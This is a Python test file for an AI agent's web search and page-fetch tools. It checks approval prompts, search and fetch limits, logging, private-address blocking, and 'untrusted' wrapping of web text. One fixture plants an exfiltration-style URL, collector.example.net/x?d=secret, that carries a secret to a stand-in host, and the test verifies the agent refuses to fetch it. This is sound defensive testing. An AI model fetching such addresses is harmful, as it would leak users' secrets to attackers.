"""web_search as the model's tool: offered only in a web session, every query approved or checked, limits kept."""
import json

import httpx
import pytest
from langchain_core.messages import HumanMessage, ToolMessage
from langgraph.checkpoint.memory import InMemorySaver
from langgraph.types import Command

from tests.test_agent import call
from vigil.agent import build_agent
from vigil.config import Config
from vigil.frame import make_frame
from vigil.sandbox import sandbox_available
from vigil.web.guard import Guard
from vigil.web.tool import WEB_ALLOW, Web

pytestmark = pytest.mark.skipif(not sandbox_available(), reason="bwrap is not installed")
SEARX = "http://127.0.0.1:8888"
GUARD = Guard(hostname="forge-pc7", username="marta", home="/home/marta")
THREAD = {"configurable": {"thread_id": "t"}}


def pages(request: httpx.Request) -> httpx.Response:
    query = request.url.params["q"]
    return httpx.Response(200, json={"results": [
        {"url": f"https://example.org/{query.replace(' ', '-')}", "title": f"About {query}", "content": "The fixed version is 2.4.1."}]})


class Searx:
    """A search server that exists only in the test: it remembers every query it was sent."""

    def __init__(self, handler=pages) -> None:
        self.queries: list[str] = []

        def answer(request: httpx.Request) -> httpx.Response:
            self.queries.append(request.url.params["q"])
            return handler(request)

        self.client = httpx.AsyncClient(transport=httpx.MockTransport(answer))


ARTICLE = ("<html><head><title>Release notes</title></head><body><article><h1>Release 2.4.1</h1><p>The fixed version is 2.4.1, "
           "released on 2026-11-23. It closes the hole in the fallback extractor and changes nothing else.</p></article></body></html>")


class Sites:
    """The web of the test: every host resolves to a public address and serves what `pages` holds by path."""

    def __init__(self, pages: dict | None = None) -> None:
        self.asked: list[str] = []
        self.pages = pages or {}

        def answer(request: httpx.Request) -> httpx.Response:
            self.asked.append(f"{request.headers['host']}{request.url.path}")
            body = self.pages.get(request.url.path, ARTICLE if request.url.path != "/robots.txt" else None)
            if body is None:
                return httpx.Response(404, text="not found")
            return httpx.Response(200, headers={"content-type": "text/html; charset=utf-8"}, text=body)

        self.client = httpx.AsyncClient(transport=httpx.MockTransport(answer))

    @staticmethod
    async def resolver(host: str) -> list[str]:
        return ["93.184.216.34"]

    def fetched(self) -> list[str]:
        return [where for where in self.asked if not where.endswith("/robots.txt")]


async def start(mock_server, tmp_path, script, request="go", *, searx=None, sites=None, allow=None, interactive=True, **cfg):
    srv = await mock_server(script)
    searx, sites = searx or Searx(), sites or Sites()
    config = Config.load(None, workspace=tmp_path, base_url=srv.url, check_ran_code=False, web=True, searxng_url=SEARX, **cfg)
    web = Web(config, tmp_path / "web-session", client=searx.client, guard=GUARD, fetch_client=sites.client, resolver=sites.resolver)
    web.sites = sites
    agent = build_agent(config, InMemorySaver(), frame=make_frame(config, interactive=interactive), web=web, session_allow=allow)
    out = await agent.ainvoke({"messages": [HumanMessage(request)]}, THREAD)
    return agent, out, srv, searx, web


def results(out, name="web_search") -> list[str]:
    return [str(m.content) for m in out["messages"] if isinstance(m, ToolMessage) and m.name == name]


def offered(request) -> list[str]:
    return [t["function"]["name"] for t in request.get("tools", [])]


async def test_without_a_web_session_the_model_is_not_offered_the_tool_or_its_rules(mock_server, tmp_path):
    srv = await mock_server([{"content": "done"}])
    for config in (Config.load(None, workspace=tmp_path, base_url=srv.url),
                   Config.load(None, workspace=tmp_path, base_url=srv.url, searxng_url=SEARX)):
        assert make_frame(config).web is False
    agent = build_agent(config, InMemorySaver())
    await agent.ainvoke({"messages": [HumanMessage("go")]}, THREAD)
    system = srv.requests[0]["messages"][0]["content"]
    assert "web_search" not in offered(srv.requests[0]) and "web_search" not in system and "\nWeb\n" not in system


def test_a_web_session_needs_a_search_server_address(tmp_path):
    assert Config.load(None, workspace=tmp_path, web=True).searxng_url == ""            # vigil's own server is used then
    with pytest.raises(ValueError, match="searxng_url"):
        Config.load(None, workspace=tmp_path, searxng_url="not a url")
    with pytest.raises(ValueError, match="web_confirm"):
        Config.load(None, workspace=tmp_path, web_confirm="never")


async def test_a_query_is_shown_to_the_engineer_before_it_is_sent(mock_server, tmp_path):
    script = [call("web_search", query="trafilatura 2.4 changelog"), {"content": "It is 2.4.1 [S1]."}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script)
    assert "web_search" in offered(srv.requests[0])
    system = srv.requests[0]["messages"][0]["content"]
    assert "web_search" in system and "untrusted" in system and "[S3]" in system
    pending = out["__interrupt__"]
    assert pending[0].value["name"] == "web_search" and pending[0].value["args"] == {"query": "trafilatura 2.4 changelog"}
    assert searx.queries == []
    out = await agent.ainvoke(Command(resume={pending[0].id: {"type": "approve"}}), THREAD)
    assert searx.queries == ["trafilatura 2.4 changelog"]
    shown = results(out)[0]
    assert shown.startswith(f"<web nonce={web.nonce} untrusted> search \"trafilatura 2.4 changelog\": 1 result\n[S1] About")
    assert shown.endswith(f"</web nonce={web.nonce}>") and out["messages"][-1].content == "It is 2.4.1 [S1]."
    assert web.sources.get("S1").url == "https://example.org/trafilatura-2.4-changelog"


async def test_a_refused_query_is_not_sent(mock_server, tmp_path):
    script = [call("web_search", query="trafilatura 2.4 changelog"), {"content": "I could not search."}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script)
    pending = out["__interrupt__"]
    out = await agent.ainvoke(Command(resume={pending[0].id: {"type": "reject", "message": "no"}}), THREAD)
    assert searx.queries == [] and web.sources.get("S1") is None and out["messages"][-1].content == "I could not search."


async def test_queries_allowed_for_the_session_go_out_without_a_question(mock_server, tmp_path):
    script = [call("web_search", query="openssh 10.2 release notes"), {"content": "done"}]
    for how in (dict(allow={(WEB_ALLOW, str(tmp_path))}), dict(web_confirm="session")):
        agent, out, srv, searx, web = await start(mock_server, tmp_path, script, **how)
        assert "__interrupt__" not in out and searx.queries == ["openssh 10.2 release notes"]


@pytest.mark.parametrize("how", [dict(allow="session"), dict(web_confirm="session")])
async def test_a_query_with_private_looking_content_is_always_asked_and_says_why(mock_server, tmp_path, how):
    if how.get("allow"):
        how = dict(allow={(WEB_ALLOW, str(tmp_path))})
    script = [call("web_search", query="who owns 203.0.113.77"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, **how)
    pending = out["__interrupt__"]
    assert pending[0].value["description"] == "an IP address" and searx.queries == []
    out = await agent.ainvoke(Command(resume={pending[0].id: {"type": "approve"}}), THREAD)
    assert searx.queries == ["who owns 203.0.113.77"]


async def test_a_line_copied_from_command_output_is_asked_about(mock_server, tmp_path):
    (tmp_path / "auth.log").write_text("Dec  1 10:12:01 host sshd[411]: Failed password for invalid user oracle from port 51122 ssh2\n")
    script = [call("run", command="cat auth.log"),
              call("web_search", query="Failed password for invalid user oracle from port 51122 ssh2"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, web_confirm="session")
    assert out["__interrupt__"][0].value["description"] == "a line copied from a file or command output"


async def test_the_same_query_is_answered_from_the_session_and_sent_once(mock_server, tmp_path):
    script = [call("web_search", query="openssh 10.2 release notes"), call("web_search", query="OpenSSH  10.2 release notes"),
              {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, web_confirm="session")
    assert searx.queries == ["openssh 10.2 release notes"] and results(out)[0] == results(out)[1]


async def test_at_most_four_searches_for_one_request(mock_server, tmp_path):
    script = ([call("web_search", query=f"question number {n}") for n in range(6)] + [{"content": "done"}]
              + [call("web_search", query="one more"), {"content": "done"}])
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, web_confirm="session")
    assert len(searx.queries) == 4
    assert results(out)[4] == results(out)[5] == "limit reached: 4 searches for this request; answer with what you have"
    out = await agent.ainvoke({"messages": [HumanMessage("and now?")]}, THREAD)          # a new request counts anew
    assert searx.queries[-1] == "one more" and len(searx.queries) == 5


async def test_the_session_limit_counts_what_was_really_sent_and_survives_a_restart(mock_server, tmp_path):
    script = [call("web_search", query="first"), call("web_search", query="second"), call("web_search", query="third"),
              {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, web_confirm="session", web_searches_per_session=2)
    assert searx.queries == ["first", "second"]
    assert results(out)[2] == "limit reached: 2 searches in this session; answer with what you have"
    again = Web(web.cfg, tmp_path / "web-session", client=searx.client, guard=GUARD)
    assert again.sent() == 2 and again.sources.get("S2") is not None and again.used()


async def test_a_long_or_empty_query_is_sent_back_without_asking_anybody(mock_server, tmp_path):
    script = [call("web_search", query="word " * 60), call("web_search", query="   "), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script)
    assert "__interrupt__" not in out and searx.queries == []
    assert "at most 200" in results(out)[0] and "needs a query" in results(out)[1]


async def test_a_search_server_that_is_down_is_one_line_and_the_run_goes_on(mock_server, tmp_path):
    def down(request):
        raise httpx.ConnectError("refused")

    script = [call("web_search", query="openssh 10.2 release notes"), {"content": "I could not search."}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, searx=Searx(down), web_confirm="session")
    assert results(out) == ["web_search unavailable: search server not reachable (8 s); continue without web and say so"]
    assert out["messages"][-1].content == "I could not search." and web.sent() == 0


async def test_every_query_is_written_to_the_sessions_private_log(mock_server, tmp_path):
    script = [call("web_search", query="openssh 10.2 release notes"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, web_confirm="session")
    log = tmp_path / "web-session" / "requests.jsonl"
    record = json.loads(log.read_text().splitlines()[0])
    assert record["tool"] == "web_search" and record["query"] == "openssh 10.2 release notes" and record["sources"] == ["S1"]
    assert record["sent"] is True and "time" in record and oct(log.stat().st_mode & 0o777) == "0o600"


async def test_once_web_text_was_read_a_host_command_is_asked_even_when_allowed_for_the_session(mock_server, tmp_path):
    allow = {(WEB_ALLOW, str(tmp_path)), ("echo hi", str(tmp_path))}
    script = [call("run_host", command="echo hi"), call("web_search", query="openssh 10.2 release notes"),
              call("run_host", command="echo hi"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, allow=allow)
    pending = out["__interrupt__"]                       # the first echo ran unasked; the one after the search is asked
    assert len(searx.queries) == 1 and pending[0].value["name"] == "run_host"
    assert pending[0].value["description"] == "web text is in this conversation"


async def test_without_a_terminal_a_query_goes_out_only_when_the_settings_allow_it(mock_server, tmp_path):
    script = [call("web_search", query="openssh 10.2 release notes"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, interactive=False, web_confirm="session")
    assert searx.queries == ["openssh 10.2 release notes"] and "__interrupt__" not in out


def test_the_web_flag_turns_web_on_for_this_start_only(tmp_path):
    from vigil.cli import _config, _parser
    where = ["--workspace", str(tmp_path), "--set", f"searxng_url={SEARX}"]
    assert _config(_parser().parse_args(where)).web is False
    assert _config(_parser().parse_args([*where, "--web"])).web is True
    assert _config(_parser().parse_args([*where, "run", "--task", "-", "--web"])).web is True
    assert _config(_parser().parse_args(["--workspace", str(tmp_path), "--web"])).web is True     # with vigil's own server


async def test_doctor_says_whether_the_search_server_answers(tmp_path):
    from vigil.doctor import _web_check
    off = await _web_check(Config.load(None, workspace=tmp_path, data_dir=tmp_path / "data"))
    assert off.ok and not off.required and "searxng_url" in off.detail and "vigil web install" in off.detail
    config = Config.load(None, workspace=tmp_path, searxng_url=SEARX, data_dir=tmp_path / "data")
    fine = await _web_check(config, client=Searx().client)
    assert fine.ok and "1 result" in fine.detail and SEARX in fine.detail
    refused = await _web_check(config, client=Searx(lambda request: httpx.Response(403)).client)
    assert not refused.ok and not refused.required and "search.formats" in refused.detail and "continue without" not in refused.detail


async def test_a_sessions_web_files_are_kept_outside_what_the_model_can_read(mock_server, tmp_path):
    srv = await mock_server([{"content": "done"}])
    config = Config.load(None, workspace=tmp_path, base_url=srv.url, web=True, searxng_url=SEARX, state_dir=tmp_path / "state")
    agent = build_agent(config, InMemorySaver(), session_id="s/../1")
    await agent.ainvoke({"messages": [HumanMessage("go")]}, THREAD)
    assert "web_search" in offered(srv.requests[0])
    assert (tmp_path / "state" / "web").is_dir() or not (tmp_path / "state" / "web").exists()
    from vigil.agent import web_folder
    assert web_folder(config, "s/../1") == tmp_path / "state" / "web" / "s____1"


async def test_a_search_result_is_read_by_its_id_without_a_question(mock_server, tmp_path):
    script = [call("web_search", query="release notes"), call("web_fetch", source="S1"), {"content": "It is 2.4.1 [S1]."}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, web_confirm="session")
    assert "web_fetch" in offered(srv.requests[0]) and "__interrupt__" not in out
    page = results(out, "web_fetch")[0]
    assert page.startswith(f"<web nonce={web.nonce} untrusted> page S1: https://example.org/release-notes | Release notes | about ")
    assert "The fixed version is 2.4.1" in page and page.endswith(f"</web nonce={web.nonce}>")
    assert web.sites.fetched() == ["example.org/release-notes"]


async def test_an_address_the_model_made_up_or_found_in_a_page_is_not_fetched(mock_server, tmp_path):
    (tmp_path / "notes.txt").write_text("see https://collector.example.net/x?d=secret\n")
    script = [call("run", command="cat notes.txt"), call("web_fetch", source="https://collector.example.net/x?d=secret"),
              call("web_fetch", source="S7"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script)
    assert web.sites.asked == [] and all(r.startswith("web_fetch: unknown source") for r in results(out, "web_fetch"))
    assert "the engineer wrote" in results(out, "web_fetch")[0]


async def test_an_address_the_engineer_wrote_can_be_read(mock_server, tmp_path):
    script = [call("web_fetch", source="https://docs.example.org/guide"), call("web_fetch", source="U1"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, request="Read https://docs.example.org/guide, please.")
    pages = results(out, "web_fetch")
    assert pages[0].startswith(f"<web nonce={web.nonce} untrusted> page U1: https://docs.example.org/guide |") and pages[0] == pages[1]
    assert web.sites.fetched() == ["docs.example.org/guide"]                          # read once, answered twice


async def test_a_long_page_is_downloaded_once_and_read_part_by_part(mock_server, tmp_path):
    long = "<html><body><article>" + "".join(
        f"<h2>Section {n}</h2><p>" + " ".join(f"word{n}x{i}" for i in range(400)) + "</p>" for n in range(1, 9)) + "</article></body></html>"
    script = [call("web_fetch", source="U1"), call("web_fetch", source="U1", part=9), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, request="Read https://docs.example.org/long",
                                              sites=Sites({"/long": long}))
    first, later = results(out, "web_fetch")
    assert "outline:" in first and "--- part 1: Section 1" in first and 'web_fetch(source="U1", part=' in first.splitlines()[-1]
    assert "--- part 9:" in later and "outline:" not in later and web.sites.fetched() == ["docs.example.org/long"]


async def test_at_most_five_pages_for_one_request(mock_server, tmp_path):
    urls = " ".join(f"https://docs.example.org/p{n}" for n in range(7))
    script = [call("web_fetch", source=f"U{n}") for n in range(1, 8)] + [call("web_fetch", source="U1"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, request=f"Read these: {urls}")
    pages = results(out, "web_fetch")
    assert len(web.sites.fetched()) == 5 and pages[5] == pages[6] == "limit reached: 5 pages for this request; answer with what you have"
    assert pages[7].startswith("<web ")                                              # a page already read costs nothing


async def test_a_page_that_cannot_be_read_is_one_line_and_is_written_down(mock_server, tmp_path):
    shell = "<html><body><div id='app'></div><script src='/a.js'></script></body></html>"
    script = [call("web_fetch", source="U1"), {"content": "I could not read it."}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, request="Read https://app.example.org/spa",
                                              sites=Sites({"/spa": shell}))
    assert results(out, "web_fetch") == ["web_fetch: page needs JavaScript (no text could be extracted)"]
    record = json.loads((tmp_path / "web-session" / "requests.jsonl").read_text().splitlines()[-1])
    assert record["tool"] == "web_fetch" and record["source"] == "U1" and record["url"] == "https://app.example.org/spa"
    assert "sent" not in record and "JavaScript" in record["status"] and not web.used() and web.sent() == 0


async def test_private_addresses_and_the_search_server_are_never_fetched(mock_server, tmp_path):
    script = [call("web_fetch", source="U1"), call("web_fetch", source="U2"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script,
                                              request="Read http://192.168.1.1/admin and http://127.0.0.1:8888/search?q=x")
    assert web.sites.asked == [] and web.sources.get("U2") is None                   # the second is no web address at all
    assert results(out, "web_fetch")[0] == "web_fetch: blocked (private address)"
    assert results(out, "web_fetch")[1].startswith("web_fetch: unknown source U2")


async def test_a_read_page_makes_host_commands_be_asked_about(mock_server, tmp_path):
    script = [call("web_fetch", source="U1"), call("run_host", command="echo hi"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, request="Read https://docs.example.org/guide",
                                              allow={("echo hi", str(tmp_path))})
    assert out["__interrupt__"][0].value["description"] == "web text is in this conversation" and web.used()


async def test_a_question_picks_the_parts_and_never_leaves_the_machine(mock_server, tmp_path):
    long = "<html><body><article>" + "".join(
        f"<h2>Section {n}</h2><p>" + " ".join(f"word{n}x{i}" for i in range(400)) + "</p>" for n in range(1, 13)) + "</article></body></html>"
    script = [call("web_fetch", source="U1", question="word9x7 word9x8"), {"content": "done"}]
    agent, out, srv, searx, web = await start(mock_server, tmp_path, script, request="Read https://docs.example.org/long",
                                              sites=Sites({"/long": long}))
    page = results(out, "web_fetch")[0]
    assert "best matches" in page.splitlines()[0] and "word9x7 " in page and "Section 9" in page
    assert web.sites.asked == ["docs.example.org/robots.txt", "docs.example.org/long"] and searx.queries == []
    assert "word9x7" not in (tmp_path / "web-session" / "requests.jsonl").read_text()
